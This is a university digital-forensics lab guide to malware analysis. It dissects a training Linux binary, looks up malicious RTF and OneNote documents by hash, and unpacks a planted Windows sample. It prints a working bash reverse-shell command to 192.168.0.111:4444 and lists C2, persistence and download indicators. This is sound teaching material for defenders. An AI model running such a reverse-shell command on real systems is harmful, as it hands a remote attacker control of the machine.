# Malware Analysis

> 🇬🇷 [Ελληνική έκδοση (Greek version)](README_GR.md)

Malware, short for malicious software, is a term used to describe any software that causes harm or damage to a user, computer, network, or device. Malware can take many forms, including viruses, trojans, worms, spyware, adware, and ransomware. 

With the increasing reliance on technology and the internet, malware has become a prevalent threat to individuals and organizations alike, causing financial losses, data breaches, and system damage. As such, malware analysis has become a critical skill in digital forensics to help identify and mitigate these threats.

This lab serves as an introduction to different techniques and tools employed to analyze and understand the functionality and behavior of a malware.

# What Is Malware Analysis?

To quote the book "Practical Malware Analysis":

> Malware analysis is the art of dissecting malware to understand how it works, how to identify it, and how to defeat or eliminate it. And you don't need to be an uber-hacker to perform malware analysis.

Simply put, malware analysis is the process of analyzing and understanding malicious software in order to identify its behavior, characteristics, and potential impact on a system.

We can take two approaches when it comes to analyzing malware, Static Analysis and Dynamic Analysis.

## Static Analysis

Static analysis involves examining the binary code, disassembling the code, and reverse engineering. The goal of static analysis is to gain a high-level abstraction and determine if the code is potentially malicious. It is useful for identifying known malware families, as well as for developing antivirus signatures and other detection methods.

## Dynamic Analysis

Dynamic analysis is a method of analyzing malware by executing it in an isolated environment and observing its behavior, such as monitoring the system calls it makes, network connections it establishes, and its other interactions within the system. It is particularly useful for understanding how the malware interacts with the system and what it is designed to do.

> 💡 The key difference between the two approaches is that static analysis involves examining the code of the malware without executing it, while dynamic analysis involves running the malware in an isolated environment to observe its behavior.

# Getting Hands On

Now that we have a basic understanding of static and dynamic analysis, let's try them out in practice. The binary we will be analyzing is essentially a compiled version of C code available at [https://github.com/vonderchild/digital-forensics-lab/blob/main/Lab 07/files/main.c](https://github.com/vonderchild/digital-forensics-lab/blob/main/Lab%2007/files/main.c).

To begin, we can download the compiled binary using the following command:

```
wget https://github.com/vonderchild/digital-forensics-lab/raw/main/Lab%2007/files/main
```

## Initial Analysis

Before we begin our detailed analysis of the binary, it is important to identify the file type we're dealing with and extract low hanging fruits like embedded URLs, hardcoded IP addresses, or strings containing suspicious keywords.

To identify the type of file we're dealing with, let's run the `file` command:

```
$ file main
main: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=ba2f226142eb8b7032264aab8c3386d1487bcb17, for GNU/Linux 3.2.0, not stripped
```

It appears that this binary was compiled with a GNU compiler. Let's use the `strings` command to extract all the human-readable strings from the binary:

```
$ strings main 
<SNIP>

onfu -p H
'onfu -vH
 >& /qriH
/gpc/192H
.168.0.1H
11/4444 H
0>&1f

<SNIP>
```

As can be seen, some of the extracted strings contain portion of an IP address `192.168.0.111`.

Other techniques often utilized during an initial analysis include checking if the file is packed or compressed, and searching for file signatures on platforms like [VirusTotal](https://www.virustotal.com/) to see if the file has been analyzed before.

> 💡 VirusTotal is a platform that allows us to analyze suspicious files, domains, IPs and URLs to detect and analyze malware and automatically share it with the security community.

## Initial Analysis with a GUI Tool: PE Analyzer

All of the initial analysis steps above (file type, hashes, strings, packing check) can also be done with a graphical tool. Here we use **PE Analyzer** (RudeNetworks, free), a Windows tool for static analysis of executables. Load `main` with **Open file** (or drag it onto the window). The file is **not executed**: the tool only reads its bytes.

> 💡 **Why this is safe:** `main` is a Linux ELF, so Windows cannot even run it. That makes a Windows workstation a good place for *static* analysis of Linux samples, and vice versa. Dynamic analysis always belongs in an isolated VM.

### Step 1: Overview, file type and entropy

![peanalyzer1](files/images/peanalyzer1.png)

Three things are worth noting on the first screen:

- **NOT A PE FILE:** PE Analyzer is built for **PE** files (Portable Executable, the format of Windows `.exe`/`.dll` files). `main` is an ELF, not a PE, so the Sections, Imports, Exports and Resources tabs stay empty, and **a risk score of 0 does not mean the file is benign**. It only means the tool's rules, which are written for Windows, have nothing to check.
- **Strings 81 / 4 IOCs:** strings are extracted as usual, just like the `strings` command.
- **Entropy map:** entropy (bits per byte, 0–8) measures how "random" the data is. No part of the file gets near the red 7.2 line, so **the file is not packed or encrypted**. This is the packing check mentioned above.

> 🔤 **Entropy:** machine code and text usually sit around 4–6. Compressed or encrypted data approaches 8, because every byte is close to random. An executable with entropy above ~7.2 across most of it is almost certainly packed (e.g. with UPX), and string analysis will reveal little.

### Step 2: Summary, hashes

![peanalyzer2](files/images/peanalyzer2.png)

The **Summary** tab gives the MD5, SHA-1 and SHA-256 of the file. The SHA-256 `e084c637e31a1d28…72578490` is **exactly the same** as the hash in the VirusTotal link in the [Utilizing VirusTotal](#utilizing-virustotal) section. This is the right way to look a sample up: search VirusTotal for the **hash** (the **VirusTotal** button or **Tools → Look up SHA-256 on VirusTotal**) instead of uploading the file itself. That way the sample does not leak if it hasn't been analyzed before.

The red line *Missing 'MZ' DOS signature* explains why the file is not recognized as PE: every PE file starts with the bytes `4D 5A` ("MZ").

### Step 3: Hex view, magic bytes

![peanalyzer3](files/images/peanalyzer3.png)

The **Hex view** shows the first bytes: `7F 45 4C 46` = `.ELF`. These are the ELF **magic bytes**, and they are what the `file` command reads to tell us the file type. A file extension can lie; the magic bytes show what the file really is.

### Step 4: Strings & IOCs, the pieces of the command

![peanalyzer4](files/images/peanalyzer4.png)

The **Strings & IOCs** tab shows the same results as `strings`, plus the **offset** of every string in the file. The red box holds the suspicious fragments: `onfu -p H`, `'onfu -vH`, `>& /qriH`, `/gpc/192H`, `.168.0.1H`, `11/4444 H`, `0>&1f`.

Two observations:

1. The text is **ROT13**: `onfu` → `bash`, `/qri/gpc/` → `/dev/tcp/`. The digits (`192.168.0.111`, `4444`) don't change, because ROT13 only affects letters. That is why the IP was recognizable even before decoding.
2. The offsets are consecutive (`0x12DA`, `0x12E4`, `0x12F6`, …) and every fragment ends in `H`. The next step explains why.

> 💡 **Tip:** type `onfu` or `4444` in the **Search** box to filter the list. Double-clicking a string jumps to its location in the Hex view.

### Step 5: Hex view, a string built on the stack

Double-clicking `onfu -p H` (or entering `0x1280` in the **Offset** box and pressing **Go**) shows that region of code:

![peanalyzer5](files/images/peanalyzer5.png)

Each fragment is preceded by the bytes `48 B8` or `48 BA`. On x86-64 this is the instruction `movabs rax, <8 bytes>` (or `rdx`): it loads an 8-byte constant into a register, which is then stored on the stack. In other words:

```
48 B8 6F 6E 66 75 20 2D 70 20    movabs rax, 0x20702d2075666e6f   ; "onfu -p "
48 BA 27 6F 6E 66 75 20 2D 76    movabs rdx, 0x762d2075666e6f27   ; "'onfu -v"
```

`48` is the ASCII character `H`, which is why every fragment printed by `strings` ends in `H`: it is the first byte of the *next* instruction. This technique is called a **stack string**, and we see it again in the static analysis with Cutter: the assignments `string = 0x20702d2075666e6f`, `var_40h = 0x762d2075666e6f27`, … in the decompiled `main` are exactly these 8-byte pieces. Here it comes from how the compiler initializes a local `char[]` array, but a lot of malware uses it on purpose so that the full command never appears as a single string.

> 🔤 **Little-endian:** the value `0x20702d2075666e6f` is stored in memory "backwards" (least significant byte first), which is why the hex view reads `6F 6E 66 75…` = `onfu…` in the right order. For the same reason the CyberChef recipe below starts with **Swap endianness**: the values we copy from the decompiler are numbers, not memory bytes.

### Step 6: What the tool does *not* find

![peanalyzer6](files/images/peanalyzer6.png)

Selecting **Show: Any IOC** lists the 4 "IOCs" the tool found automatically. All 4 are **false positives**: `system@GLIBC_2.2.5`, `strlen@GLIBC_2.2.5` and so on are `glibc` symbol versions that merely look like e-mail addresses. Meanwhile the real C2 address `192.168.0.111:4444` was **not** detected, because it is split into pieces and ROT13-encoded. The same goes for the tool's detection rules (the **Threat indicators** tab), which only apply to PE files: on this ELF the only finding is the informational *Not a valid PE file*.

> 📚 **The lesson:** automated tools give a quick first picture, but they don't replace the analyst. A risk score of 0, an IOC list full of noise and a quiet VirusTotal report do not prove a file is benign. `main` passes every one of these automated checks, and only reading the strings and the hex view by hand reveals the reverse shell. We confirm the finding next with Cutter (statically) and with `strace` / Wireshark (dynamically).

> 💡 **Tip:** the **Export PDF / HTML / JSON** buttons save the whole analysis, hashes included, as a report. In a real investigation that is part of the case documentation. **Scan folder** analyzes every file in a folder at once, which helps when you have several samples, as in the exercises.

## Static Analysis

For static analysis, we'll be using [Cutter](https://cutter.re/), a reverse engineering tool that can disassemble and decompile binaries. Cutter provides a debugger for dynamic analysis as well, although it's currently in beta as of the time of writing.

To download and run cutter, execute the following commands:

```
wget https://github.com/rizinorg/cutter/releases/download/v2.2.0/Cutter-v2.2.0-Linux-x86_64.AppImage
chmod +x Cutter-v2.2.0-Linux-x86_64.AppImage
./Cutter-v2.2.0-Linux-x86_64.AppImage --appimage-extract
./squashfs-root/AppRun
```

After the application is launched, click Select, and open the `main` binary file you had downloaded:

![cutter1](files/images/cutter1.png)

After that, click Open, and on the Load Options window, click Ok.

![cutter2](files/images/cutter2.png)

This should bring you to the dashboard tab that displays an overview of the binary we're analyzing including its format, file type, programming language, architecture, and hashes.

![cutter3](files/images/cutter3.png)

To inspect the code of a function, we can double click the function name in the left pane, and it should display the code's disassembled version:

![cutter4](files/images/cutter4.png)

To view the decompiled C code of the same function, select Decompile from the bottom pane, then Ghidra from the bottom-right:

![cutter5](files/images/cutter5.png)

It appears that the main function begins with declaring some variables, then it assigns them some values and calls the `caesar_decode` function, after which the `system` function is called, and then finally the main function returns.

> 🚧 The decompiled code may appear more complex than the original source code because it lacks the high-level abstractions, comments, and variable names present in the original source code, making it more challenging to comprehend.

Let's now take a look at what the `caesar_decode` does:

![cutter6](files/images/cutter6.png)

As suggested by its name, `caesar_decode` takes input a pointer to an array of `char` type and key of type `int`, then it decodes the array by iterating through it and utilizing the Caesar cipher.

In the main function, we see that `caesar_decode` is called with two parameters — a pointer to the string and the hexadecimal value of `0xd`, which translates to `13` in decimal. 

Therefore, we can infer that the key used in the Caesar cipher is 13, and we can use [CyberChef](https://gchq.github.io/CyberChef/) to decode from the hexadecimal representation of the string:

![cyberchef](files/images/cyberchef.png)

The recipe can be found [here](https://gchq.github.io/CyberChef/#recipe=Swap_endianness('Hex',8,false)From_Hex('Auto')ROT13(true,true,false,13)&input=MHgyMDcwMmQyMDc1NjY2ZTZmCjB4NzYyZDIwNzU2NjZlNmYyNwoweDY5NzI3MTJmMjAyNjNlMjAKMHgzMjM5MzEyZjYzNzA2NzJmCjB4MzEyZTMwMmUzODM2MzEyZQoweDIwMzQzNDM0MzQyZjMxMzEKMHgzMTI2M2UzMAoweDI3).

This suggests that the string `bash -c 'bash -i >& /dev/tcp/192.168.0.111/4444' 0>&1` gets passed as input to the `system` function which then executes it to establish a reverse shell connection.

## Dynamic Analysis

For dynamic analysis, we can utilize tools such as `strace` or `ltrace` to monitor system calls and library calls made by the binary during runtime. Additionally, we can use tools like `Wireshark` or `tcpdump` to monitor network traffic generated by the binary.

To look for the system calls made by the binary, we can use `strace` like following:

```
$ strace ./main        
execve("./main", ["./main"], 0x7ffddfbd72d0 /* 57 vars */) = 0
brk(NULL)                               = 0x558fcb30e000

<SNIP>

clone3({flags=CLONE_VM|CLONE_VFORK, exit_signal=SIGCHLD, stack=0x7f9504944000, stack_size=0x9000}, 88) = 3874
munmap(0x7f9504944000, 36864)           = 0
rt_sigprocmask(SIG_SETMASK, [CHLD], NULL, 8) = 0
wait4(3874, bash: connect: Connection refused
bash: line 1: /dev/tcp/192.168.0.111/4444: Connection refused

<SNIP>

exit_group(0)                           = ?
+++ exited with 0 +++
```

As can be seen, the first system call is made to `execve` to begin execution of the binary. After a few other system calls, it makes a system call to `clone3`, which then calls `execve` to execute the reverse shell command. Although it is not visible in the above output, but feel free to use the `-f` option in `strace` to see it for yourself.

Similarly, we can use `ltrace` to look for any library calls made by the binary:

```
$ ltrace ./main
bash: connect: Connection refused
bash: line 1: /dev/tcp/192.168.0.111/4444: Connection refused
--- SIGCHLD (Child exited) ---
+++ exited (status 0) +++
```

Although our particular binary does not seem to be making any library calls, but this technique is often useful.

Another way to perform dynamic analysis is to use Wireshark to monitor network traffic. To do this, we can start capturing packets and then execute the binary. This will allow us to observe any network connections the binary makes and analyze the data being sent and received:

![wireshark](files/images/wireshark.png)

We can see that the binary attempts to establish a reverse shell network connection from our host system with IP `192.168.0.106` to the host with IP `192.168.0.111` on port `4444`. However, the connection fails as the other host is not listening on that port.

# Utilizing VirusTotal

We can also upload our binaries to VirusTotal to gain additional insights about the file, such as whether it is associated with known malware families or if it has been previously analyzed.

Let's try uploading the binary we just analyzed to VirusTotal. Interestingly, none of the anti-virus engines on VirusTotal detect the file as malicious, likely because it wasn't designed to cause any harm to the system. 

The detailed analysis of the binary can be found at the following link: [https://www.virustotal.com/gui/file/e084c637e31a1d280200c25af8e86959874178f041f2ec9492bf066e72578490/](https://www.virustotal.com/gui/file/e084c637e31a1d280200c25af8e86959874178f041f2ec9492bf066e72578490/detection)

![virustotal1](files/images/virustotal1.png)

As a comparison, we can refer to the VirusTotal analysis of the widely known WannaCry ransomware available at the following link: [https://www.virustotal.com/gui/file/3ecc0186adba60fb53e9f6c494623dcea979a95c3e66a52896693b8d22f5e18b/](https://www.virustotal.com/gui/file/3ecc0186adba60fb53e9f6c494623dcea979a95c3e66a52896693b8d22f5e18b/)

![virustotal2](files/images/virustotal2.png)

# Extension: Malicious Documents (Mal-Docs) with VirusTotal and Joe Sandbox

Most incidents don't start with an executable but with a **document**: an attached invoice, an application form, a note. The document is usually the first stage (dropper/downloader) that downloads or decrypts the real malware. In this extension we apply the lab's methodology to two real malicious documents from the post [Malicious Documents](https://amr-git-dot.github.io/malware%20analysis/Mal-Docs/) by Amr Ashraf:

| Sample | SHA-256 |
|---|---|
| RTF with an Equation Editor exploit | `9681ef910820d553e4cd54286f8893850a3a57a29df7114c6a6b0d89362ff326` |
| OneNote with an embedded HTA | `a870d31caea7f6925f41b581b98c35b162738034d5d86c0c27c5a8d78404e860` |

The analysis uses **hash lookups only** on [VirusTotal](https://www.virustotal.com/) and [Joe Sandbox Cloud Basic](https://www.joesandbox.com/) (**Results** menu → search). We neither upload nor open any file. The theory (document formats, exploits, sandboxes, pivoting) is in Part Γ of the Unit 07 PDF.

> ⚠️ **Warning:** a malicious document is dangerous **on any computer with Office**, not just in a VM. If you download the samples (e.g. from MalwareBazaar, with a free Auth-Key from [auth.abuse.ch](https://auth.abuse.ch/)), keep them inside the ZIP with password `infected`, change the extension (e.g. `.rtf.bin`) and analyze them only with tools that read bytes, in a Linux VM without Office.

> 🔤 **Terms:**
> - **OLE object:** an object embedded in an Office document (e.g. an equation, an Excel sheet) that opens with another program.
> - **Exploit:** code that abuses a vulnerability to run its own code, with no user action beyond opening the file.
> - **HTA (HTML Application):** an HTML page with script, executed by `mshta.exe` with the rights of a normal program.
> - **Sandbox:** automated dynamic analysis: the sample runs in a VM while processes, files, registry and network are recorded.

## Sample 1: RTF with an Equation Editor exploit

### Step 1: Detections and tags on VirusTotal

Search VirusTotal for the RTF's SHA-256:

![maldoc vt rtf detection](files/images/vt_rtf_detection.png)

Note three things: the **extension** in the name compared with the file-type icon on the right (the file is not what its name says), the **detection ratio**, and the **tags** under the name, which mention embedded OLE objects, an exploit and CVE vulnerabilities. Read the names the vendors give too: some contain the CVE, one contains the name of the builder that made the document.

### Step 2: Details, history and names

![maldoc vt rtf details](files/images/vt_rtf_details.png)

The **Details** tab gives the hashes (MD5, SHA-1, SHA-256), the similarity hashes (SSDEEP, TLSH), the **Magic** field, which describes the format as `file` sees it, the **History** (when it was created, first seen and submitted) and every **name** it has circulated under.

### Step 3: Relations and Behavior

![maldoc vt rtf relations](files/images/vt_rtf_relations.png)

**Relations** shows what the file talked to when it ran in sandboxes, and which files it wrote. Careful: not everything here is an IOC. Every Windows/Office VM makes its own connections (internet connectivity checks, telemetry), and they show up here with 0 detections. Separate that noise from the attacker's address.

![maldoc vt rtf behavior](files/images/vt_rtf_behavior.png)

**Behavior** aggregates results from several sandboxes and maps the behavior to **MITRE ATT&CK** tactics and techniques (Execution, Stealth, Discovery, etc.).

### Step 4: The Joe Sandbox analysis

In Joe Sandbox, **Results** → search for the SHA-256:

![maldoc joe rtf search](files/images/joe_rtf_search.png)

There is one public analysis, with the same file submitted under a random name: a hash search finds a file whatever it is called. Open the **Full Report**:

![maldoc joe rtf overview](files/images/joe_rtf_overview.png)

The overview gives the verdict, the score, the **Signatures** sorted by severity, and a screenshot of the decoy document as the sandbox saw it. **General Information** (further down) shows which OS and Office version the analysis ran on.

![maldoc joe rtf process tree](files/images/joe_rtf_tree.png)

For documents, the **Process Tree** is the most revealing finding. Follow the chain: which program started the Equation Editor (`EQNEDT32.EXE`), and what did it start in turn? A legitimate document never starts the Equation Editor.

![maldoc joe rtf yara](files/images/joe_rtf_yara.png)

In **Yara Signatures**, check which rules matched the original sample and which matched files written to disk. One of those files has an image extension, but the rules describe something very different.

![maldoc joe rtf behavior graph](files/images/joe_rtf_graph.png)

The **Behavior Graph** shows the whole chain in one diagram and ends in a network connection (the black node): address, port and provider.

> 📚 **The lesson:** the RTF has no macros. It runs code through an **exploit** in the Equation Editor the moment it opens, with no "Enable Content". The strongest detection is not the hash, which changes with every sample, but the parent-child relationship `WINWORD.EXE → EQNEDT32.EXE`, which stays the same.

## Sample 2: OneNote with an embedded HTA

### Step 5: The file on VirusTotal

![maldoc vt onenote detection](files/images/vt_one_detection.png)

Look at the **Popular threat label**, the categories and the family labels: which malware family is the file attributed to?

![maldoc vt onenote relations](files/images/vt_one_relations.png)

**Relations → Bundled Files** shows what the `.one` contains: a script and images. The images are the decoy: an "Open" button placed over the script so the user runs it with a double-click. In the **Details** tab, compare the TrID and Magika fields.

### Step 6: Joe Sandbox and pivoting

![maldoc joe onenote search](files/images/joe_one_search.png)

The `.one` hash is **not** on Joe Sandbox. That doesn't mean the file is benign, only that nobody submitted it publicly. Instead of uploading it, we **pivot** to an IOC from the post: the address `139.99.117.17`, from which the HTA downloads its payload with `curl.exe`.

![maldoc joe pivot search](files/images/joe_one_pivot_search.png)

![maldoc joe pivot report](files/images/joe_one_pivot_report.png)

The IP search finds one analysis. Compare its "URL" with the curl command in the post, and think about whether its verdict is about the C2 or about how the submission was made.

> 💡 **Tip:** static analysis of the same files (in a VM only) uses `rtfobj sample.rtf.bin`, `rtfdump.py -f O sample.rtf.bin` and `rtfdump.py -s 540 -H sample.rtf.bin` for the RTF, and `onedump.py sample.one.bin` for the OneNote file. The HTA is deobfuscated by removing the `5&` sequences (`body.replace(/5&/g, "")`).

> 📚 **VirusTotal or Joe Sandbox?** VirusTotal answers "is it known? when did it appear? under which names? what is it related to?". Joe Sandbox answers "what does it **do** when opened?" with a process tree, behavior graph, dropped files and PCAP. Both free services are **public**: never upload your organization's confidential files.

# Extension: Static Analysis of PE Files with pefile, Detect It Easy and 010 Editor

The lab sample `main` is a Linux ELF file. Most incidents in corporate networks, however, involve Windows executables, that is **PE** (Portable Executable) files. This extension applies static analysis (SAST) to three PE files, the same three that the [pefile](https://github.com/erocarrera/pefile) documentation uses as examples:

| File | Role in the analysis |
|---|---|
| `Invoice_Nov2026.exe` | Packed executable. The lab's training sample, compressed with UPX and carrying planted indicators (IOCs). |
| `kernel32.dll` | Legitimate, signed system file. It serves as a reference for what a clean PE looks like. |
| `TinyPE.exe` | The smallest possible PE (97 bytes), with overlapping headers. It shows how tools behave on files that break the conventions of the format. |

The four exercise samples (`tasks/`) are then analysed with **Cutter** and **Ghidra**, the code of each sample is explained and the flags are recovered. The static findings are confirmed dynamically with **System Informer**, the successor of Process Hacker.

> ⚠️ **Warning:** `Invoice_Nov2026.exe` is harmless. It prints a message, creates a mutex, waits 120 seconds and exits. It does not touch the network and does not write to the registry. The URLs and keys it contains are planted for the exercise and use the reserved `.example` domain. We still apply the discipline we would apply to real malware: dynamic execution happens only in an isolated VM with a snapshot.

## Preparing the workstation

The analysis runs on Windows 10/11, preferably in a VM. Create the folder `C:\Lab07` and download into it the lab files from the [files/pe](files/pe) folder of the repository, together with the `tasks` folder. Copy `kernel32.dll` from your own system (`C:\Windows\System32\kernel32.dll`), so its hash and version will differ from the ones in the screenshots.

| Tool | Version | Source | Use |
|---|---|---|---|
| Python 3 + pefile | 2024.8.26 | `python -m pip install pefile` | Headers, sections, imports, exports, version info |
| Detect It Easy (DIE) | 4.0.0 | [github.com/horsicq/Detect-It-Easy](https://github.com/horsicq/Detect-It-Easy) (`die_win64_4.0.0.zip`) | Packer and compiler identification, entropy, strings |
| 010 Editor | 17.0.2 (trial) | [sweetscape.com/010editor](https://www.sweetscape.com/010editor/) (`010EditorWin64Portable.zip`) | Hex editor with binary templates (`EXE.bt`) |
| UPX | 5.3.1 | [github.com/upx/upx](https://github.com/upx/upx/releases) | Unpacking the sample |
| Cutter | 2.5.0 | [github.com/rizinorg/cutter](https://github.com/rizinorg/cutter/releases) | Disassembly, graph, decompiler |
| Ghidra | 12.2 (requires JDK 25) | [github.com/NationalSecurityAgency/ghidra](https://github.com/NationalSecurityAgency/ghidra/releases) | Decompiler |
| System Informer | 4.0 | [github.com/winsiderss/systeminformer](https://github.com/winsiderss/systeminformer) | Dynamic confirmation (processes, handles, memory) |
| IDA Free | 9.x | [hex-rays.com/ida-free](https://hex-rays.com/ida-free) (free account required) | Alternative disassembler/decompiler |

Extract DIE to `C:\Lab07\tools\die` and UPX to `C:\Lab07\tools\upx`, and add both folders to the `PATH` of the current PowerShell session:

```powershell
cd C:\Lab07
$env:PATH = "C:\Lab07\tools\upx;C:\Lab07\tools\die;" + $env:PATH
python -m pip install pefile
python -c "import pefile; print(pefile.__version__)"
upx --version
```

![pe setup](files/images/pe_setup.png)

The script [pe_triage.py](files/pe/pe_triage.py) groups the basic pefile checks. It takes the file and, optionally, the sections to print: `hdr` (headers), `sec` (sections), `imp` (imports), `exp` (exports), `ver` (version info), `sig` (Authenticode signature), `warn` (parser warnings). The script **only reads** the file and never executes it.

> 🔤 **Terms:**
> - **Section:** a region of the PE with common properties, e.g. `.text` (code), `.rdata` (constant data), `.rsrc` (resources).
> - **Import Address Table (IAT):** the table of functions from other DLLs that the program uses. It reveals what the program can do.
> - **imphash:** a hash of the import list. Samples of the same family often share an imphash.
> - **Packer:** a tool that compresses or encrypts an executable. The original code is restored in memory only at run time.

## Scenario

An employee in the accounting department of a company in Athens received an email with a "November invoice" attached. The EDR on the workstation quarantined `Invoice_Nov2026.exe` before the user opened it. The incident response team asks you to analyse the sample statically, extract indicators of compromise to hunt for on the other workstations, and assess its capabilities.

## Part 1: The packed sample

### Step 1: First identification with Detect It Easy

Open `die.exe` and drag `Invoice_Nov2026.exe` onto the window (or run `die.exe C:\Lab07\Invoice_Nov2026.exe`). Enable **Advanced** on the right so that the analysis buttons appear.

![pe die packed](files/images/pe_die_packed.png)

DIE reports **`Packer: UPX (5.31) [NRV, brute]`**: the file was compressed with UPX 5.31, using the NRV algorithm at maximum compression (`--brute`). The `(Heur)` lines are heuristic findings and are not based on a signature:

- `Section #0 ("UPX0") has RWX + EP in non-code section + Empty IAT data directory`: a section that is readable, writable and executable at once, an entry point outside the code section and an empty IAT data directory. This combination is typical of packers.
- `Linker: Microsoft Linker (2.46)` and `Compiler: Microsoft Visual C/C++` are **wrong**. The sample was compiled with MinGW GCC. Because the packer has replaced the headers, DIE guesses from the fields that remain. Heuristic findings always need confirmation.

The **Time date stamp** field shows `2026-11-23 05:14:07`. DIE displays the time in the **local time** of the analysis workstation (here UTC+2). The report always records UTC: `2026-11-23 03:14:07 UTC`, as pefile will show.

### Step 2: Entropy

Click **Entropy**. The overall entropy is **7.64** and DIE marks the file **packed (95%)**. The `UPX1` section has an entropy of **7.86** along its whole length, while `.rsrc` stays at 4.43.

![pe die entropy](files/images/pe_die_entropy.png)

The command-line version `diec` gives the same result and is useful for automation and reports:

```powershell
diec Invoice_Nov2026.exe
diec -e Invoice_Nov2026.exe
```

![pe diec packed](files/images/pe_diec_packed.png)

> 📚 **Why `.rsrc` is not compressed:** By default UPX leaves the version info and the icon uncompressed, so that Explorer can display them without running the program. This is why the next step still finds readable metadata inside a packed file.

### Step 3: Headers, sections and imports with pefile

```powershell
python pe_triage.py Invoice_Nov2026.exe warn hdr sec imp ver
```

![pe pefile packed](files/images/pe_pefile_packed.png)

The output collects the structural features that prove packing independently of any signature:

1. **Section names `UPX0`, `UPX1`:** UPX does not hide them, but an attacker can rename them, so they are not enough on their own.
2. **`UPX0`: RawSize 0x0, VirtSize 0xF000:** it occupies nothing on disk but reserves 60 KB in memory. The original code is decompressed there at run time.
3. **`RWX` permissions** on both sections: the unpacking code must write to a region and then execute it. pefile flags this with a warning.
4. **AddressOfEntryPoint 0x14DE0 in `UPX1`:** execution starts in the packer stub, not in the application code.
5. **Only 4 imports from `KERNEL32.DLL`** (`LoadLibraryA`, `GetProcAddress`, `VirtualProtect`, `ExitProcess`): they are enough for the stub to rebuild the whole import table in memory. The imphash `9aebf3da4677af9275c461261e5abde3` is shared by many UPX files and does not characterise this sample.
6. **CheckSum 0x0:** UPX zeroes the header checksum. Microsoft files always carry a valid checksum, as kernel32.dll will show.

![pe die sections](files/images/pe_die_sections.png)

![pe die imports packed](files/images/pe_die_imports_packed.png)

### Step 4: Version info and masquerading

In DIE, **PE → Resources → Version** (or the `ver` output of pe_triage):

![pe die version](files/images/pe_die_version.png)

| Field | Value | Note |
|---|---|---|
| CompanyName | Adobe Systems Incorporated | A claim that is checked against the digital signature |
| FileDescription | Invoice Viewer | Matches the email lure |
| OriginalFilename | `syncsvc.exe` | **Does not match** the name `Invoice_Nov2026.exe` |
| InternalName / ProductName | syncsvc / InvoiceSync | The tool's real name |

`OriginalFilename` is written at compile time. When it differs from the file name on disk, the file has been renamed, usually to deceive the user. The "Adobe" claim is checked in Step 9.

### Step 5: The packed file in 010 Editor

010 Editor is a hex editor with **binary templates**: scripts that describe a file format and colour the bytes by structure. Open the file with **File → Open File**. If the template does not run automatically, install `EXE.bt` from **Templates → Template Repository** and run it with **Templates → Run Template** (F5). From the command line:

```powershell
C:\Lab07\tools\010Editor\AppData\010Editor.exe C:\Lab07\Invoice_Nov2026.exe -template:"EXE.bt"
```

![pe 010 packed](files/images/pe_010_packed.png)

The **Template Results** pane shows the file hierarchy: `DosHeader`, `DosStub`, `NtHeader`, three `SectionHeaders`, `Section[0]` named `UPX1` with a size of 5200h bytes, the resource table and the relocation table. Clicking a row selects the matching bytes in the hex view. Offset 0x200 shows the `5.31.UPX!` marker that the packer writes before the compressed data.

> 💡 **Tip:** The first start of 010 Editor shows the trial licence (30 days) and a welcome window. Accept or close them yourself before the analysis.

### Step 6: Unpacking with UPX

Now that the packer is identified with certainty, we can remove it statically, without executing anything. Always work on a **copy**:

```powershell
copy Invoice_Nov2026.exe Invoice_unpacked.exe
upx -d Invoice_unpacked.exe
diec Invoice_unpacked.exe
python pe_triage.py Invoice_unpacked.exe sec
```

![pe upx unpack](files/images/pe_upx_unpack.png)

The file grows from 24,064 to 45,568 bytes and gets ten ordinary sections (`.text`, `.data`, `.rdata`, `.idata`, `.rsrc` and so on) with entropy below 6.3. The entropy of `.text` (6.22) is typical of machine code.

![pe die unpacked](files/images/pe_die_unpacked.png)

> ⚠️ **Hashes after unpacking:** `upx -d` rebuilds a functionally equivalent file, not the bit-for-bit original. The SHA-256 of `Invoice_unpacked.exe` (`c011062e…f670d609`) will not be found in any database. The report records the hash of the **original** sample as the IOC and notes that the unpacked file is a product of the analysis.

### Step 7: Strings and indicators of compromise

On the unpacked file, click **Strings** in DIE. Type `invoice` in the filter of the String column:

![pe die strings invoice](files/images/pe_die_strings_invoice.png)

and then `INV-`:

![pe die strings inv](files/images/pe_die_strings_inv.png)

The indicators that were invisible in the packed file appear:

| Indicator | Value | Type |
|---|---|---|
| C2 URL | `http://cdn-invoice-update.example/api/v2/beacon.php` | Network |
| User-Agent | `Mozilla/5.0 (Windows NT 10.0; Win64; x64) InvoiceSync/2.1` | Network |
| Registry key | `Software\Microsoft\Windows\CurrentVersion\Run`, value `InvoiceSync` | Host (persistence) |
| Copy path | `%APPDATA%\InvoiceSync\syncsvc.exe` | Host |
| Mutex | `Global\INV-7731-SYNC` | Host |
| Identifier | `INV-7731-ATHENS` | Configuration (possibly a campaign or victim ID) |

### Step 8: Imports after unpacking

```powershell
python pe_triage.py Invoice_unpacked.exe imp
```

![pe pefile imports unpacked](files/images/pe_pefile_imports_unpacked.png)

![pe die imports unpacked](files/images/pe_die_imports_unpacked.png)

`KERNEL32.DLL` now provides 18 functions, among them `CreateMutexA`, `GetComputerNameA` and `Sleep`. The imphash changes to `00b44403554971b8815fded4d9cae601`. Note what is **missing**: there is no registry function (`RegOpenKeyExA`, `RegSetValueExA`) and no network function (`InternetOpenA`, `WinHttpOpen`). The strings of Step 7 therefore describe a **configuration**, not a capability that the imports prove. Real malware often loads such functions dynamically with `GetProcAddress`, so the conclusion "the capability is absent" requires code analysis (Cutter, Ghidra) and cannot be drawn from the IAT alone.

### Step 9: Dynamic confirmation with System Informer

System Informer is the successor of Process Hacker, from the same authors. Process Hacker 2.39 is no longer maintained, but the features we use are the same. In an isolated VM, run the sample and open `SystemInformer.exe` (standard user rights are enough for your own processes). Type `Invoice` in the search box at the top right:

![pe si process](files/images/pe_si_process.png)

Double-clicking the process opens its properties. The **General** tab shows the signature check:

![pe si general](files/images/pe_si_general.png)

**(UNVERIFIED) Adobe Systems Incorporated** means that the file names Adobe as its publisher but carries no valid digital signature. Genuine Adobe software is always signed. The parent process is the `powershell.exe` that launched it.

In the **Handles** tab, filter for `INV`:

![pe si mutex](files/images/pe_si_mutex.png)

The handle of type **Mutant** named `\BaseNamedObjects\INV-7731-SYNC` is the mutex from Step 7. The `Global\` prefix in the code maps to the kernel's `\BaseNamedObjects` namespace. Static analysis predicted the mutex and dynamic analysis confirmed it.

![pe si memory](files/images/pe_si_memory.png)

